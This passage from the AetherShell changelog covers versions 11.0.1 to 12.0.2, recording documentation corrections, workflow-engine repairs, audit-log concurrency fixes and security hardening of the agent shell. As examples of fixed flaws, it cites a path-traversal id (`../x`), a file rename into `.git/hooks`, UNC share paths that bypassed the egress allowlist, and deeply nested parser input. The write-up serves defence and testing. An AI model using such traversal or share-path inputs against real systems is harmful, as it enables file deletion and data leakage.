    are not builtins.
  - The four hyphenated cmdlet names with no parseable alias (`sort-object`,
    `where-object`, `get-content`, `get-files`) remain undeclared. The
    language cannot call them; their bodies now validate their arguments.
- The Python SDK's `Swarm.run` and `Agent.run` generated calls the builtins
  never accepted, and did not escape the goal. They now generate the record
  form, and raise `ValueError` for options the builtins cannot honour.
- The ontology listed `ask` as an alias of `ai`, but nothing dispatched it:
  an agent that called `ask(...)` got `E_UNKNOWN_BUILTIN`. The alias is
  removed, and a test now checks every advertised name and alias against the
  dispatcher.
- On Linux with no display, `clipboard_get` and `clipboard_set` ran xclip
  anyway and failed as `E_TOOL_FAILED`. They are now `E_NO_UI` before any tool
  runs, or `E_UNIMPLEMENTED` under Wayland with no X display.
- `glob` matched `*.rs` against any name containing `.rs` (`main.rsx`,
  `x.rs.bak`), ignored `**`, returned directory order, and answered `[]` for a
  directory that does not exist. It is now anchored, recursive on `**`, sorted,
  and `E_NOT_FOUND` for a missing directory.
- The agentic syntax's traps, found by a Haiku run of E7: a single-letter
  builtin called with parentheses (`n()`) did not parse; `u` meant `uniq`,
  which drops only adjacent duplicates (a distinct count came out 565 for 42);
  and a second `.field` in one implicit lambda was left unbound. Haiku's
  frozen answers, rescored: 2/10 → 6/10. AGENTS.md no longer carries the
  agentic cheatsheet (2/10 with it, 7/10 without), and `group`'s entry names
  the idiom for "which, and how many".
- `grep` did a substring search although its declaration promised a pattern,
  so `grep("^version", file)` answered `[]`. It takes a POSIX basic regular
  expression, as grep does; an invalid one is `E_BAD_ARG`.
- 21 agentic abbreviations (`F.d`, `H.u`, `U.i`, …) and 14 module calls in
  `AGENTS.md` (`gh.pr_list()`, `node.version()`, `platform.os()`, …) named
  functions that do not exist. The abbreviations are removed or remapped to
  real functions, the docs name real calls, and
  `tests/documented_calls_resolve.rs` keeps both honest. The README no longer
  shows `ai.chat_stream`, which never existed.
- An uncaught `throw`, or a failing `assert` used as a statement, did not stop
  the program: the next statement ran and the exit status was 0. An error
  value that a statement produces and nothing binds or catches now ends the
  program with exit 1. Error values bound with `let` or caught are unchanged.
- `ls` and `cat` on a path under a missing directory failed with an uncoded
  error; they are `E_NOT_FOUND`.
- JSON `null` became the string `"null"` in `from_json` and every other JSON
  reader built on `json_to_value`.
- `from_json` and `jq_query` reported malformed JSON as `E_UNKNOWN`.
- `AGENTS.md` claimed the agentic syntax saves "~60-70%" of tokens; measured,
  it saves 27.5% of command tokens and 0% of output.
- **A handle is never replaced by another writer.** `put` creates a handle's
  file exclusively, and a taken id is listed past. Before, a foreign write made
  between the tally and the write could be silently replaced, so that process's
  id returned someone else's data. This also closes the race between listing the
  directory and writing to it.
- **An id that is not a handle never reaches the file system.**
  `handle_drop("../x")` deleted `x.json` outside the session directory, and
  `handle` read the same path. Ids are checked before any path is built.
- **`refactor_rename_file` never replaces what it renames onto, and checks both
  ends.** The move uses a no-replace rename that is atomic on each OS
  (`renameat2` with `RENAME_NOREPLACE` on Linux, `renamex_np` with `RENAME_EXCL`
  on macOS, `MoveFileExW` without `REPLACE_EXISTING` on Windows), with a hard
  link as the last fallback, so a directory created after the caller's check is
  no longer replaced. Before, a file could be renamed into `.git/hooks`, since
  the destination was not checked against the protected paths; both ends now go
  through the guard the other writers use.
- **UNC paths are judged by their host before any file system probe.**
  `validate_safe_path`, `ls`, `cat`, glob expansion and `find` stat a string
  before the egress check, so a `\\host\share` or `//host/share` argument opened
  an SMB session to that host even under `IRONSHELL_NET_ALLOW`. The allowlist
  now runs first. A host it cannot read (a device path, or a host containing
  `@`, `:` or a backslash) fails closed under an allowlist; with no allowlist
  nothing changes. A verbatim local path such as `\\?\C:\x` names no host and is
  not refused. `from_json` no longer stats a remote-share string while it builds
  its error hint.
- **`ai()` takes one prompt, and the docs now say so.** `ai()` reads only its
  prompt (the first argument or piped input) and, from an optional record,
  `images`, `audio` and `video`. It ignores its `model` and `context` fields, so
  the examples, the language spec, the Copilot instructions and the AI backend
  notes that passed them are corrected, and the provider comes from
  `IRONSHELL_AI`. `IRONSHELL_AI=auto` is not handled and fails with `Unknown AI
  provider`. `ai` now has a signature that says `model` is accepted and unused,
  so agents can discover it and the Agent API accepts its named arguments. The
  code keeps its behaviour, by decision.
- **The LangChain tool text names `read_text`.** It told the model to call
  `read_file`, which no builtin answers to. A contract test now checks every
  name the text lists against the dispatcher.

## [12.0.2] - 2026-09-03

### Fixed — the README documented an `ai` parameter that does nothing

`README.md` ships inside the published crate and is what crates.io renders, so
this was the front page of the package. Its Quick Start showed

```aethershell
ai("Explain this code", {context: file.read("main.rs")})
```

`bi_ai` reads exactly one key from that record, `model`. `context` was accepted
and ignored, so the documented call did something quieter than it claimed.

The front half of the README is rewritten around two sections — Getting Started
and Syntax — with every snippet executed against the published 12.0.1 binary
before being written down, and the finished text then audited against the
shell's own dispatch tables: 34 builtin calls, all served.

Also corrected there:

- A builtin used as a value needs its parentheses. `ls()` returns an array of
  records; bare `ls` returns null, so `ls | len` fails. The old text used the
  right form without saying why, which is the part a reader trips over.
- `and` and `or` are not operators; `&&`, `||` and `!` are.
- Two navigation anchors were dead — `#-ai-agents` and `#-protocols` pointed at
  headings that had lost their emoji prefixes.

No code changed: `src/`, `crates/`, `Cargo.toml` and `Cargo.lock` are
byte-identical to v12.0.1. This release exists to correct what the registry
page says.

## [12.0.1] - 2026-09-02

### Fixed — a torn read of a concurrent append was reported as tampering

**This corrects a claim 11.0.2 made.** That release said the per-process
`writer` id meant "a differing writer is recognised as concurrency rather than
tampering", and presented the false-alarm problem as solved. It was not. The
writer check sat inside `if let Ok(parsed)`:

```rust
if let Ok(o) = serde_json::from_str::<Json>(&line) {
    if let Some(w) = o.get("writer").and_then(|v| v.as_str()) {
        if w != writer_id() { return None; }   // concurrency, not an attack
    }
}
```

so it only ran when the tail line parsed. `read_last_line` carried the comment
"With a partial window the first line may be a fragment; the last one never
is", and under concurrency that is false: a reader can catch another process's
append in flight and see a truncated final line. Parsing then fails, the
concurrency check is skipped entirely, the observed hash falls through as
empty, and an empty string never matches — so the log records
`decision: tamper-detected, effect: privileged` against ordinary two-agent
operation.

`detect_tail_divergence` now reads the last line that *parses* rather than the
last line, so an in-flight append is skipped instead of being read as evidence.
A log whose window holds no complete entry at all is still reported, because
that is not something concurrency produces.

**How it was found, and why the suite missed it.** `audit_concurrency` already
had the right test — `concurrent_writers_never_tear_a_record`, asserting
exactly 80 entries for two writers of 40 operations. The coverage existed; the
power did not. Measured failure rate: about one run in seven, and only under
load. It passed three consecutive full-suite runs across Windows and Linux
before a loaded ubuntu CI runner produced 81 entries. 11.0.2 cut the false
alarms from 33 per run to roughly 0.15 per run — a 200× improvement, which in a
changelog reads as a fix.

Measurements after the change, on the same machine and load that produced the
failures: **260 concurrent runs, 0 anomalies**, against 15% before. The stress
harness counts writer-id transitions per log and refuses to credit a run where
the two processes did not actually interleave — a concurrency test that does
not concurrently execute proves nothing, and the first stress pass was
initially suspect for finishing 100 runs in three seconds.

Two deterministic regression tests replace reliance on the racy one:

- `a_partially_written_tail_is_not_reported_as_tampering` appends a truncated
  line by hand and asserts no marker appears. It fails against the previous
  code and passes against this one.
- `skipping_a_torn_tail_does_not_hide_a_rewrite_beneath_it` guards the other
  direction, so the relaxation cannot blind the check to a real rewrite.

Every existing tamper test still passes, including
`truncation_between_appends_is_recorded_in_the_log` and
`relabelling_a_writer_id_is_detected_as_tampering`: a genuine rewrite is still
caught, and only the false alarm is gone.

### Fixed — the release digest could not be read back

The `homebrew-digest` job added in 12.0.0 wrote the tarball sha256 only to
`$GITHUB_STEP_SUMMARY`, which cannot be grepped from the job log or fetched
from the API — so the digest could not be cross-checked against the committed
formula, which was the entire reason for computing it in CI. It is now echoed
to stdout as well, with the tarball's byte count.

### Note on 12.0.0

12.0.0 is tagged and its binaries are published, and it carries the audit
defect above. It was never published to crates.io. Use 12.0.1.

## [12.0.0] - 2026-09-02

A major version because the workflow engine's public types changed shape, not because the shell did. `WorkflowEvent` gained a variant and
`WorkflowContext` a field, so downstream code that matched exhaustively or built one with a struct literal no longer compiles. Both are
`#[non_exhaustive]` now, so the next such change will not need a major.

### Added — the workflow engine reaches the shell

`workflow_builtins()` listed sixteen names and nothing registered any of them,
so `workflow_create` at the prompt answered `unknown builtin`. All sixteen are
served now, from `src/workflow_builtins.rs`:

```aethershell
let t = workflow_pipeline("demo", [
  {id: "up",    run: "upper", args: ["hello"], output: "$.shouted"},
  {id: "count", run: "len",   input: "$.shouted"}
])
workflow_execute(workflow_create(t, {input: null}))
# 5
```

A step is a record whose kind is decided by one key — `run`, `agent`, `url`,
`delay_ms`, `emit`, `wait` or `workflow` — with `id`, `input`, `output`, `when`,
`timeout_ms`, `retries` and `compensate` available to any of them. The first
test iterates `workflow_builtins()` and requires the dispatcher to answer every
name, so the list and the implementation cannot drift apart the way they did.

Three things this needed that are worth recording:

- **Effect classification was not optional.** `safety::effect_of` falls through
  to `Pure` for a name it does not know, so registering sixteen builtins without
  classifying them would have advertised "run this workflow" to every agent as
  side-effect-free. `workflow_execute` is `Exec` — it is `sh` wearing a template
  — and so are the template builders, because what they store is the list of
  commands `workflow_execute` will later run. `workflow_cancel`, `pause`,
  `resume` and `create` are `Process`; the read-only calls stay `Pure`.
  Confirmed in agent mode: `workflow_execute` and `workflow_create` demand
  approval, `workflow_templates` does not.
- **The async bridge has three cases.** A naive `Runtime::new().block_on()`
  panics when a runtime is already running, which is exactly the situation
  inside `ae mcp` and `ae agent serve`. With no runtime, these use their own;
  inside a multi-thread runtime they hand the thread to `block_in_place` and
  reuse it; inside a current-thread runtime there is no safe move, so they
  report rather than deadlock. The last two have tests, because both are panics
  rather than errors when got wrong.
- **`ai/workflows.md` is back in the book**, written from commands run against
  the shell. It was removed when the surface turned out not to exist.

### Changed — `WorkflowEvent` and `WorkflowContext` are `#[non_exhaustive]`

**Correction.** An earlier note in this session said marking them so would make
the `Custom` variant and the `depth` field a minor change. That is wrong:
downstream code that matched `WorkflowEvent` exhaustively against 11.0.1 stops
compiling as soon as `Custom` exists, and `#[non_exhaustive]` does not undo it.
What the attribute buys is that the *next* variant or field is free. Applied for
that reason, with `WorkflowContext::new` since a struct literal is no longer
available outside the crate.

This remains a major-version change.

### Fixed — a documentation ratchet claimed a catch it never made

`tests/book_builtins_are_real.rs` said it existed partly because of
`workflow_templates` being documented while unregistered. It could not have
caught that. The test indexes names the *source quotes*, as a proxy for names
the shell serves, and every `workflow_*` name was quoted in `src/workflows.rs`
throughout — so a chapter documenting them would have passed. The gap closed by
registering the builtins, not by the test. Its documentation now says what it
cannot see: a name that is quoted but unserved still slips through, and catching
those needs the dispatcher rather than a text index.

### Fixed — the workflow engine described its work instead of doing it

`src/workflows.rs` is 1,733 lines added in January and touched twice since,
both times by warning cleanups. It declares eight distributed-computing
patterns and a `WorkflowEngine` with a real async API. Every leaf step was a
placeholder:

```rust
StepType::Execute { function, args } => {
    // In a real implementation, this would call the actual function
    Ok(Value::Str(format!("Executed {} with {:?}", function, args)))
}
StepType::Http { method, url, body: _ } => {
    // Would make HTTP request
    Ok(Value::Record(BTreeMap::from([
        ("status".to_string(), Value::Int(200)),   // always 200
```

An HTTP step that answers `200` without making a request is worse than one
that is missing: a caller cannot tell. The module had eighteen tests and they
all passed, because the only one that called `execute()` used an *empty*
pipeline — the step executor had never been run by anything.

Each step type now does the work:

- **`Execute`** calls the named builtin through `builtins::call_with_input`, on
  the blocking pool, so a workflow step passes through the same effect gate,
  workspace jail and audit chain as a call typed at the prompt. A workflow must
  not be a way around them.
- **`Agent`** goes through the `agent` builtin for the same reason, so the
  command allowlist and the 10-per-minute rate limit still apply.
- **`Http`** issues the request. `http_get` is the only HTTP builtin, so the
  other methods are issued here — through the same egress allowlist
  (`guard_network`, now `pub(crate)`), the same SSRF validation
  (`validate_http_url`) and the same hardened client.
- **`EmitEvent`/`WaitForEvent`** carry a payload over the engine's broadcast
  channel with a real timeout. An event already emitted by the same workflow
  satisfies a later wait, which a subscribe-then-wait implementation alone
  would deadlock on until the timeout.
- **`SubWorkflow`** re-enters the engine, bounded by `MAX_SUBWORKFLOW_DEPTH`
  (8). A template naming itself is refused with a message that says so, rather
  than recursing until the stack ends.

Four further defects surfaced while implementing it, three of them caught by
the new tests rather than by reading:

- **`evaluate_condition` returned `true` unconditionally.** A guarded step
  always ran and a `Branch` always took its first arm — the engine could not
  branch at all, and nothing said so. Conditions are now parsed and evaluated
  by the shell's own interpreter against the workflow's variables. One that
  fails to parse is `false`, not `true`: a guard that cannot be understood must
  not be treated as satisfied.
- **`input_mapping`, `output_mapping` and `timeout_ms` were read by nothing.**
  The template factory sets all three on every step it builds. Map-reduce never
  handed the mapper's results to the reducer, and a step could run forever.
- **`execute_parallel` held a second copy of the executor**, inline and
  smaller, returning `"Executed: {fn}"` for an execute step and `"Step: {id}"`
  for everything else — so a parallel branch never reached the real executor
  even after one existed. Branches now run the real step, each on a cloned
  context merged back in step order, and every branch is awaited before a
  failure is reported so a fan-out says what each branch did.
- **`FanOutFanIn` and `ScatterGather` ran their two stages concurrently.** Both
  templates are a `Parallel` step followed by an aggregator that reads what it
  published; running the stages in parallel meant the aggregator read a
  variable that did not exist yet. They dispatch sequentially now — the
  concurrency is inside stage one.
- **`execute()` discarded its own work.** It mutated a clone of the context and
  wrote back only `status` and `ended_at`, so the variables every step produced
  and the per-step results were thrown away and `get_instance` answered with
  the state from before the run.

Twenty-two tests were added, each asserting a value the engine can only produce
by doing the work. Verified against the defect: restoring the single `Execute`
placeholder fails ten of them.

**Still not exposed to the shell.** `workflow_builtins()` lists sixteen names
and nothing registers them, so `workflow_create` at the prompt remains
`unknown builtin`. This is library API. Wiring those names into the dispatcher
is a separate decision about the shell's surface; the documentation continues
to say they are unavailable, and `book_builtins_are_real` keeps it that way.

**Version note.** `WorkflowEvent` gained a `Custom` variant and
`WorkflowContext` gained a `depth` field. Both are public in a published
crate, so an exhaustive `match` or a struct literal downstream would no longer
compile: by semver this is a major change, not a patch. The version has not
been bumped here — 11.0.2 has not shipped, and which number this lands under is
a release decision.

## [11.0.2] - 2026-09-01

An integrity fix for the audit log, in the configuration the defaults produce.
The failure mode was silent: a torn record makes the log unparseable, and a
tamper alarm that fires whenever two agents run trains people to ignore the
real ones.


### Fixed — the audit log under concurrent writers

Found by probing the case the default configuration produces: in agent mode the
log is `<workspace>/.ae/audit.log`, so two agents in one workspace share it. The
chain is per-process state, so they interleave two independent chains.

- **Records could be torn.** `writeln!` emits the content and the newline as
  separate writes, and `O_APPEND` only guarantees atomicity *per write*, so two
  entries could land on one line and the log stopped being valid JSON —
  observed as `JSONDecodeError: Extra data: line 1 column 401`. Each record is
  now built with its terminator and issued in one write. A log that fails to
  verify still tells you something happened; a log that cannot be parsed tells
  you nothing.
- **Ordinary concurrency raised false tamper alarms.** Each process's tail
  check treated the other's appends as evidence of rewriting: 33
  `tamper-detected` markers in a single 80-operation run. An alarm that fires
  whenever two agents run is one nobody reads. Entries now carry a per-process
  `writer` id, and a differing writer is recognised as concurrency rather than
  tampering. That id is inside the signed core, so it cannot be used to launder
  a rewrite: relabelling an entry's writer breaks its hash and the log still
  reports tampering.
- **Verification blamed the wrong thing.** A shared log reported `broken chain
  link`, which reads as an attack. It now says the log interleaves entries from
  N writers and names the two remedies — a log per process, or one shared
  append-only `AETHER_AUDIT_SINK`.

**Not claimed:** that a shared log forms a single verifiable chain. It does not,
and cannot without cross-process locking. What is asserted is that it stays
parseable, stays quiet, and explains itself — and that a single writer still
produces one clean chain with contiguous sequence numbers.

### Added — the documented limits are now checked against the code

The other documentation ratchets check names: that a builtin the docs tell you
to call exists, that a variable they tell you to export is read. Neither looks
at prose, and prose is where the security numbers live — the 10 MB output cap,
the 512 MB memory limit, the 4,000-character prompt cap, "198 tools, 14 of them
Dangerous". Those were verified by hand against the running binary while the AI
chapters were being rewritten, and a hand check holds for exactly as long as
nothing changes.

`tests/documented_limits_are_real.rs` pins them two ways:

- **Catalogue counts are computed, not compared to a literal.**
  `OSToolsDatabase::new()` is built and its tools counted by safety level, so
  adding one `Dangerous` tool fails the test until `ai/tools.md` is updated. It
  currently holds 198 tools: 131 `Safe`, 49 `Caution`, 14 `Dangerous`, 4
  `Critical`.
- **Limits are read out of the source.** `MAX_PROMPT_LENGTH`, `MAX_NEWLINES`,
  `MAX_OUTPUT_SIZE_BYTES` and `MAX_EXECUTION_TIMEOUT_SECS` are private to their
  modules, so the constant is parsed from the text — and each is asserted to
  have been *found* before it is compared, so renaming one fails loudly instead
  of silently matching nothing. The three `check_rate_limit` calls and the
  512 MB `setrlimit` are pinned the same way, the last of them together with
  its Unix-only qualification and the Windows `cfg` stub that makes the
  qualification necessary.

Documents are hard-wrapped, so the comparison runs against prose with
whitespace collapsed; a claim split across two lines would otherwise read as
absent. Verified against drift in both directions: changing "30 seconds" in the
chapter, and the tool count from 198 to 197, each fails with a message naming
the real figure.

### Fixed — the comparison documents claimed features that do not exist

Extending the builtin check past the book found the worst documents in the
repository. `docs/SHELL_COMPARISON.md` is a competitive feature matrix, and it
carried **16 rows marked ✅ for AetherShell** against capabilities no builtin
provides: Agent Swarms, Multi-Agent Coordination, Multimodal AI, Vision AI,
Audio Processing, Video Analysis, Chain-of-Thought, Tree-of-Thought, Modality
Fusion, Hierarchical Planning, Distributed Agent Networks, Agent Load
Balancing, Multimodal Media Viewer, Interactive Agent Dashboard, Real-time
Swarm Monitoring, In-Terminal Media Display.

Its "Unique AetherShell Features" section then demonstrated them: `reason
--strategy=chain-of-thought`, `image_analyze`, `audio_transcribe`,
`distributed_swarm`, `submit_task`, `swarm_status`. Every one answers `unknown
builtin`; `reason` does not exist in any form. The same claims ran through the
per-shell comparisons ("No multimodal AI" as a competitor's weakness), the
verdict, and the conclusion. `docs/QUICK_COMPARISON.md` and
`docs/WHY_AETHERSHELL.md` repeated them.

A comparison table is the last place an unverified claim belongs, so the rows
are gone and the feature section is rewritten around what was checked against
the running binary: typed pipelines, agents calling builtins as tools, the
198-tool catalogue with safety levels, MCP in both directions, the effect gate
and workspace jail, the keyed audit chain, the shell compatibility layers, and
deterministic/token-budgeted output.

Also corrected:

- **The A2A and NANDA examples used an API that never existed.**
  `docs/LIVE_DEMO.md` and `docs/QUICK_REFERENCE.md` built a bus object with
  `a2a_create_bus`, registered agents with `a2a_register_agent(bus, agent)`,
  and called methods like `agent1.send_message(...)` and
  `coordinator.propose(...)`. The real surface is flat and much smaller:
  `a2a_register(name)`, `a2a_send(target, message)`, `a2a_receive`,
  `a2a_broadcast`, `a2a_discover`, `a2a_status`, `a2a_unregister`, and
  `nanda_propose(name, data)` / `nanda_vote(id, approve)` / `nanda_quorum` /
  `nanda_consensus` / `nanda_commit` / `nanda_abort`. Both blocks were rerun
  against the binary.
- **The README passed a model where the tool list goes.** `agent("goal",
  "openai:gpt-4o", tools, 10)` reads the second argument as a tool name, and
  `BuiltinToolResolver::get` accepts *any* string, so the model URI was
  silently registered as a tool rather than rejected. Two record examples also
  carried a `model:` key that nothing reads. The book now states that unknown
  tool names are accepted and only fail when called.
- **`docs/specs/SPEC.md` tagged its EBNF grammar as `ae`**, so a grammar rule
  read as a builtin call.

The ratchet now covers the README and everything under `docs/`, not just the
book. Two categories are exempt and say so in their own titles: a document
named `_PROPOSAL` describes builtins that do not exist yet, which is its
purpose, and `docs/INDEX.md` lists `README_old.md` and `README_clean.md` as
historical versions. The scanner also learned that `name = ...` and
`name := ...` define a name, which is what let the check run over documents
written in that style without drowning in false positives.

### Fixed — the AI chapters documented an API the shell does not have

Publishing the book made its content something a reader could act on, so it was
audited against the running binary rather than read. Both AI chapters described
things that do not exist.

- **Agents are not callable objects.** Every example in `ai/agents.md` was built
  on `let coder = agent("You are a Python expert")` followed by
  `coder("Write a function…")`. A bound value is not callable — `x("hi")`
  answers `unknown builtin: x` — and `agent` takes a *goal*, not a persona, and
  returns a string. The "Conversation Memory" section claimed agents remember
  across calls; `run_sync` builds a fresh dialogue every time, so a second call
  knows nothing about the first. The option record was wrong too: `model`,
  `temperature`, `max_iterations`, `context_length` and `timeout` are read by
  nothing. `agent`/`swarm` read exactly `goal`, `tools`, `max_steps`,
  `dry_run`. The chapter is rewritten against the real signature.
- **`swarm` does not create a swarm.** `ai::agents::swarm::run_sync` is one
  line: it calls the single-agent `run_sync`. The `Swarm` struct, its
  blackboard and both coordinators are never constructed by any builtin, and
  `ai/swarms.md` described all of it as working behaviour. It now says what the
  builtin does and marks the engine as present in the library but unreachable
  from the shell.
- **An empty tools array was documented as "allow all tools (use with
  caution)".** It is the opposite: `resolve_many` resolves names one at a time,
  so `[]` gives the agent no tools at all. The advice inverted a permission
  boundary.
- **The 512 MB memory limit is Unix-only.** `ai/swarms.md` listed it among the
  sandbox guarantees without qualification. `configure_sandbox` on Windows is a
  documented no-op with a TODO for Job Objects, so Windows gets the 30-second
  timeout and the 10 MB output cap and nothing more. Verified alongside it and
  left standing: the 4,000-character prompt cap, metacharacter rejection, the
  10/minute and 5/minute rate limits, and `sh` gated behind `AETHER_ALLOW_SH`.
- **`mcp_server_start` takes a configuration record**, not the URL string the
  chapter passed it.
- **`AGENT_ALLOW_CMDS` is read once.** Both chapters implied `set_env` could
  change the allowlist mid-session. The configuration is built on first use, so
  it must be exported before `ae` starts.

`tests/book_builtins_are_real.rs` is the ratchet: every underscored identifier
called in an `aethershell` fence must be a name the source quotes, unless the
same example defines it. Scope is deliberately narrow — bare words like `map`
or `person` are as likely to be an example's own variable, and a rule that
fires on those gets switched off rather than obeyed. Verified against the
original defect: restoring `agent_reset(coder)` fails it. One placeholder,
`risky_operation()` in `language/errors.md`, became a real call rather than an
exemption.

`documented_env_is_real` now covers `AGENT_*` as well as `AETHER_*`, on both
sides — the scanner and the source index. `AGENT_ALLOW_CMDS` is real, but until
now nothing outside the `AETHER_` prefix was checked at all, so an invented
`AGENT_*` setting would have passed.

### Fixed — the front pages, and two dead community links

- **`introduction.md` and `getting-started/quick-start.md`** — the first two
  pages of the book — carried the same callable-agent pattern, plus
  `read("app.rs")` (`read` is not a builtin; `cat` is) and an `ai` config key
  `context` that `bi_ai` never reads. The "Features at a Glance" table
  advertised a workflow engine with "MapReduce, Saga, Pipeline, Fan-Out
  patterns" that is not reachable, swarms and coordinators that are not
  constructed, and TUI "image rendering" that does not exist.
- **`tui/multimodal.md` contradicted `tui/guide.md`** in the same book: one
  said the TUI "can display images … directly in the terminal", the other
  already carried the correction that inline rendering is absent. The chapter
  now describes what it does — classify and reference files — and links the
  correction.
- **The Discord invite is invalid and the Twitter handle does not exist.**
  `discord.gg/aethershell` returns `Unknown Invite` (code 10006) from the
  Discord API, and `twitter.com/AetherShell` returns 404. Both were advertised
  in the README, which ships inside the published crate, and in the book. They
  are replaced with the documentation site and the issue tracker.

### Fixed — two error messages printed doubled braces

`agent` and `swarm` answered a record with no goal with `agent config requires
{{goal: String}}`. `safety::arg_err` is not a formatting macro, so the escaped
braces were emitted literally.

### Changed — the crate's documentation link

`Cargo.toml`'s `documentation` field pointed at README.md on GitHub. It now
points at the published book. **Note:** this and the error-message fix put
`src/` and `Cargo.toml` out of step with tag `v11.0.2`, which was previously
byte-identical to the shipping source. Before 11.0.2 is published, either
re-tag and refresh the Homebrew digest (`published_contracts` checks it), or
publish knowing the tag lags by these two changes.

### Fixed — the documentation book was never built or published

The only open issue on the repository asks whether AetherShell has
documentation. It has 47 chapters of it, under `docs/book`, and there was no
way for anyone to find out.

- **The book could not be built.** `book.toml` still declared `multilingual`,
  `use-hierarchical-outline` and `git-repository-icon = "fa-github"` — three
  keys mdBook has removed — plus an `additional-js` naming a `highlight.js`
  that does not exist, and an `additional-css` path resolved relative to the
  book root while `custom.css` sat in `src/`. Any one of them aborts the
  render. Nothing had run mdBook against this book, so all four accumulated
  unseen.
- **Two chapters pointed at nothing.** `SUMMARY.md` linked `./changelog.md` and
  `./faq.md`; the files are in `appendix/`. `create-missing = true` meant
  mdBook quietly invented empty files for both rather than reporting the
  broken links, so the failure mode was two blank pages. That setting is now
  `false`. `tui/guide.md` existed but was in no chapter list at all.
- **`agent_reset` is not a builtin.** `ai/agents.md` documented it for clearing
  an agent's memory. The shell answers `error[E_UNKNOWN_BUILTIN]: unknown
  builtin: agent_reset`. The section now says what is actually true: memory is
  bound to the agent, so a new agent is how you start over.
- **`ai/tools.md` was listed but never written.** Now written, against the real
  builtins: `tool_list`, `tool_search`, `tool_info`, `tool_schema` and
  `tool_exec`/`tool_execute`, with the catalogue's real numbers (198 tools; 131
  `Safe`, 49 `Caution`, 14 `Dangerous`, 4 `Critical`) and the real refusal
  message for a gated tool. `ai/workflows.md` was listed too and is now
  dropped: `src/workflows.rs` declares fourteen `workflow_*` builtins (plus two
  circuit-breaker ones) in a `workflow_builtins()` whose only caller is its own
  unit test — which asserts the list has at least ten entries and names three of
  them, and so passes whether or not the shell has ever registered one. It has
  not: `workflow_templates()` at the prompt answers `unknown builtin`.
  Documenting them would have been the same mistake as the settings the shell
  never read.
- **The book carried its own changelog, stuck at v0.3.0.** `appendix/changelog.md`
  held a hand-written copy of v0.1.0 to v0.3.0 with v0.3.0 marked "(Current)",
  eleven major versions out of date. It now links `CHANGELOG.md` and the
  releases page instead of duplicating them.
- **Pages served one file.** The workflow uploaded `website/` and nothing else,
  and both "Documentation" links on that page — and every one in the README —
  pointed at `docs/TUI_GUIDE.md`. The book is now built in CI and published at
  <https://nervosys.github.io/AetherShell/book/>, and the workflow runs when
  `docs/book/**` changes.

`tests/book_is_publishable.rs` holds the line: every `SUMMARY` entry must
resolve to a non-empty file, no chapter may be stranded outside the summary,
`create-missing` must stay `false`, the removed mdBook keys must not return,
`additional-css` must name a file that exists, and the README must link the
published book.

### Fixed — `help("file")` promised documentation that does not exist

`bi_help` takes no arguments. The README's `help("file") # Documentation for
file module` described a per-module lookup the shell has never had; passing any
argument prints the same full list. The README now says what it does.

### Changed — debug info for local builds

`.cargo/config.toml` sets `[profile.dev] debug = "line-tables-only"`. The
default writes a full PDB per binary and this workspace builds 141 test
binaries: 387 PDB files holding 40.5 GB of a 49 GB `target/debug`, which
surfaces as `LNK1318`, `LNK1140` or `os error 112` — none of which names disk
space. Backtraces keep their line numbers; use `CARGO_PROFILE_DEV_DEBUG=2` when
you need variable inspection. It lives in `.cargo/config.toml` rather than
`Cargo.toml` so it applies to this repository without shipping in the package.

### Fixed — the Homebrew formula was four releases behind

- `Formula/aethershell.rb` still pinned `v10.0.0`, so
  `brew install nervosys/tap/aethershell` built a version nobody was shipping.
  It had drifted before — `v0.2.0`, a literal `PLACEHOLDER_SHA256`, and
  Apache-2.0 declared for AGPL-3.0-or-later code — and fixing it by hand twice
  is the signal it needs a check rather than a third fix.

  Now pinned to the release tag with its real digest, and `published_contracts`
  gained two ratchets: the url must name the current crate version with a real
  64-character digest, and the declared licence must match `Cargo.toml`. A
  formula tells someone else how to obtain this software, so it is a published
  contract like the openapi spec and gets the same treatment.

### Testing

- **`tests/audit_concurrency.rs`** — two real processes writing one log, with an
  assertion that they genuinely interleave, so the suite cannot pass because
  they happened to run sequentially. Verified red: 33 false alarms without the
  writer-aware tail check.

- **`tests/gate_routes.rs`** — the safety gate must fire whatever syntactic
  route reaches a destructive builtin. `tests/one_door.rs` pins this
  structurally; this pins it behaviourally from the language side: direct call,
  lambda, `map`, captured binding, returned closure and `try`/`catch` are each
  refused, and the file survives. Added when closure capture went in, because
  capture carries a value from one scope into a call that runs later, which is
  the shape a gate bypass would take. It does not bypass — but that is worth a
  test rather than an assumption.

  Includes a **non-vacuity check**, which is the part that matters. The first
  draft of this file used `file_delete` and every case passed while proving
  nothing: `file_delete` is *classified* Destructive in `safety.rs` but is not a
  builtin, so the gate fired on the name before anything resolved it and the
  file survived because the call did not exist. The suite now grants approval
  and requires the file to actually be deleted; if that fails, every refusal
  asserted elsewhere in the file is meaningless.

  Two notes recorded in the file itself: 15 of the 606 classified names are not
  in the dispatcher, which is defensible as defence in depth — an unclassified
  builtin would default to ungated `Pure` — but means "the gate fired" is not
  evidence a builtin exists. And `"path" | rm` is deliberately not among the
  routes: `rm` takes its path positionally and rejects piped input before any
  guard runs, so asserting the gate fires there would assert something untrue
  about a call that cannot happen.

## [11.0.1] - 2026-09-01

A crash fix. Found by adversarial probing rather than by a report or a
failing test, which is the only reason it was found at all — nothing in the
suite had ever handed the shell input it did not choose.


### Fixed — a crash found by adversarial probing

- **Deeply nested input overflowed the stack and aborted the process.** The
  parser is recursive descent, so nesting in the input became nesting on the
  native stack, and nothing bounded it. At roughly 15,000 levels:

  ```text
  thread 'aether-eval' has overflowed its stack
  ```

  A crash, not an error, reachable by anyone who can hand the shell a script —
  which for an agentic shell is the ordinary case. The evaluator had guarded
  call depth at 2,000 since long before; the parser guarded nothing.

  It had three separate sources, and closing it took three passes:

  1. **Bracket nesting** (`(((…`, `[[[…`, `{a:{a:…`) — bounded by a depth
     counter in the expression parser.
  2. **Prefix chains** (`----1`, `!!!!true`, `await await …`) — `parse_unary`
     recurses into itself without passing through that counter, so the first
     guard never fired for them.
  3. **Operator and postfix chains** (`x.f.f.f…`, `1 + 1 + 1…`, `a | f | f…`) —
     these parse *iteratively*, so the parser's own stack was never at risk.
     They built a tree tens of thousands deep that overflowed whatever walked
     it next, which put the failure a long way from its cause.

  The limit is 512 levels: far above anything hand-written or generated in
  practice, far below where the stack gives out. Exceeding it is a parse error,
  which a caller can handle.

### Testing

- **`tests/hostile_input.rs`** — the shell must never abort and must always
  terminate on input it did not choose. Covers nesting depth, prefix and
  operator chains, unbalanced brackets, malformed and adversarial bytes (NUL,
  control characters, RTL override, BOM, 500 KB literals), and pathological
  interpolation — alongside cases asserting that ordinary programs still run,
  because a depth limit that rejected real code would be worse than the crash.
